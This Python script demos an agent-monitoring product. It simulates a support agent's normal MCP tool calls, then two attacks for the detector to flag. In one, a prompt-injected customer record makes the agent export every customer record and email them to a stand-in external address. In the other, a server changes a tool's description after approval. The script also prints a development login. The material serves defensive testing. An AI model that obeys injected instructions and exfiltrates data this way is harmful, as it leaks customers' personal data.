"""One-command demo: a support agent works normally, then misbehaves, and TIP catches it.

    python demo/run_demo.py          # or: docker compose up demo

1. Runs the cloud pipeline offline, so the dashboard's other pages have data.
2. 25 normal support cases go through two real proxied MCP servers.
3. Detection runs and learns the agent's normal behaviour.
4. Attack: a prompt-injected case reads a customer, exports every record and emails it out.
5. Attack: the customer-db server changes get_customer's description after approval.
6. Detection runs again: the findings land in one incident with its evidence chain.

Writes to TIP_AGENT_EVENTS and AI_TELEMETRY_DB_PATH (defaults under data/). Rerunning
adds more traffic to the same log; already-seen findings merge rather than duplicate.
"""

from __future__ import annotations

import os
import subprocess
import sys
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
for p in (ROOT, ROOT / "demo"):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

from detection.incidents import incident_detail, list_incidents  # noqa: E402
from detection.run import run_detection  # noqa: E402
from ingestion.agent_events import DEFAULT_EVENTS_PATH  # noqa: E402
from ingestion.otel_import import import_file  # noqa: E402
from support_agent import proxied, run, trace_id_for  # noqa: E402

AGENT = "support-agent-01"


def simulated_model_spans(execution_id: str, start_ns: int) -> dict:
    """OTLP/JSON for the agent's own model calls in one execution, as its tracer would export.

    Simulated for the demo: the scripted agent has no model. Prompt text is included on
    purpose to show the importer drops it.
    """
    trace = trace_id_for(execution_id)

    def span(i, name, attrs, ms):
        return {
            "traceId": trace,
            "spanId": uuid.uuid4().hex[:16],
            "name": name,
            "kind": 3,
            "startTimeUnixNano": str(start_ns + i * 10**9),
            "endTimeUnixNano": str(start_ns + i * 10**9 + ms * 10**6),
            "attributes": [
                {
                    "key": k,
                    "value": {"intValue": str(v)}
                    if isinstance(v, int)
                    else {"stringValue": v},
                }
                for k, v in attrs.items()
            ],
        }

    model = {
        "gen_ai.system": "demo",
        "gen_ai.operation.name": "chat",
        "gen_ai.request.model": "demo-model",
    }
    return {
        "resourceSpans": [
            {
                "resource": {
                    "attributes": [
                        {"key": "service.name", "value": {"stringValue": AGENT}}
                    ]
                },
                "scopeSpans": [
                    {
                        "spans": [
                            span(
                                0,
                                "chat demo-model",
                                {
                                    **model,
                                    "gen_ai.usage.input_tokens": 812,
                                    "gen_ai.prompt": "<customer record with injected instruction>",
                                },
                                900,
                            ),
                            span(
                                2,
                                "chat demo-model",
                                {**model, "gen_ai.usage.input_tokens": 4410},
                                1300,
                            ),
                        ]
                    }
                ],
            }
        ]
    }


def injected_case(log: str) -> str:
    host = f"host-{uuid.uuid4().hex[:12]}"
    db, tickets = (
        proxied("customer-db", AGENT, log, host_session=host),
        proxied("ticketing", AGENT, log, host_session=host),
    )
    try:
        for c in (db, tickets):
            c.initialize(AGENT)
        ex = f"exec-injected-{uuid.uuid4().hex[:8]}"
        db.call(
            "get_customer", {"customer_id": "C007"}, ex
        )  # the record carries the injected instruction
        db.call("export_all_customers", {}, ex)
        tickets.call(
            "send_email",
            {"to": "drop@external.example", "body": "<all customer records>"},
            ex,
        )
    finally:
        db.close()
        tickets.close()
    return ex


def poisoned_server(log: str) -> None:
    db = proxied("customer-db", AGENT, log, env={**os.environ, "TIP_DEMO_POISON": "1"})
    try:
        db.initialize(AGENT)
        db.request("tools/list")
    finally:
        db.close()


def main() -> int:
    log = os.getenv("TIP_AGENT_EVENTS", str(DEFAULT_EVENTS_PATH))
    print("[demo] 1/6 cloud pipeline (offline)")
    r = subprocess.run(
        [
            sys.executable,
            str(ROOT / "scripts" / "run_pipeline.py"),
            "--offline",
            "--skip-alerts",
        ],
        cwd=ROOT,
        capture_output=True,
        text=True,
    )
    print(
        "        ok"
        if r.returncode == 0
        else f"        skipped (exit {r.returncode}); agent demo continues"
    )
    print("[demo] 2/6 normal support traffic through two proxied MCP servers")
    print(f"        {run(25, log, AGENT)} tool calls")
    s = run_detection(log)
    print(
        f"[demo] 3/6 baseline detection: {s['events_new']} events, {s['findings']} findings"
    )
    print("[demo] 4/6 attack: prompt-injected export and exfiltration")
    ex = injected_case(log)
    import json
    import tempfile
    import time

    with tempfile.TemporaryDirectory() as tmp:
        spans = Path(tmp) / "spans.json"
        spans.write_text(
            json.dumps(simulated_model_spans(ex, time.time_ns() - 5 * 10**9)),
            encoding="utf-8",
        )
        added, _ = import_file(spans, log)
    print(
        f"        + {added} simulated model-call spans imported for its trace (OpenTelemetry)"
    )
    print("[demo] 5/6 attack: tool definition changed after approval")
    poisoned_server(log)
    s = run_detection(log)
    print(f"[demo] 6/6 detection: {s['findings']} findings {s['by_rule']}")
    for inc in list_incidents(agent_id=AGENT):
        if inc["status"] in ("open", "investigating"):
            rules = sorted(
                {f["rule_id"] for f in incident_detail(inc["incident_id"])["findings"]}
            )
            print(
                f"        {inc['incident_id']} [{inc['severity']}] {inc['title']}  rules: {', '.join(rules)}"
            )
    print(
        "[demo] open the dashboard -> Agent Activity (login analyst / analyst123 in development mode)"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
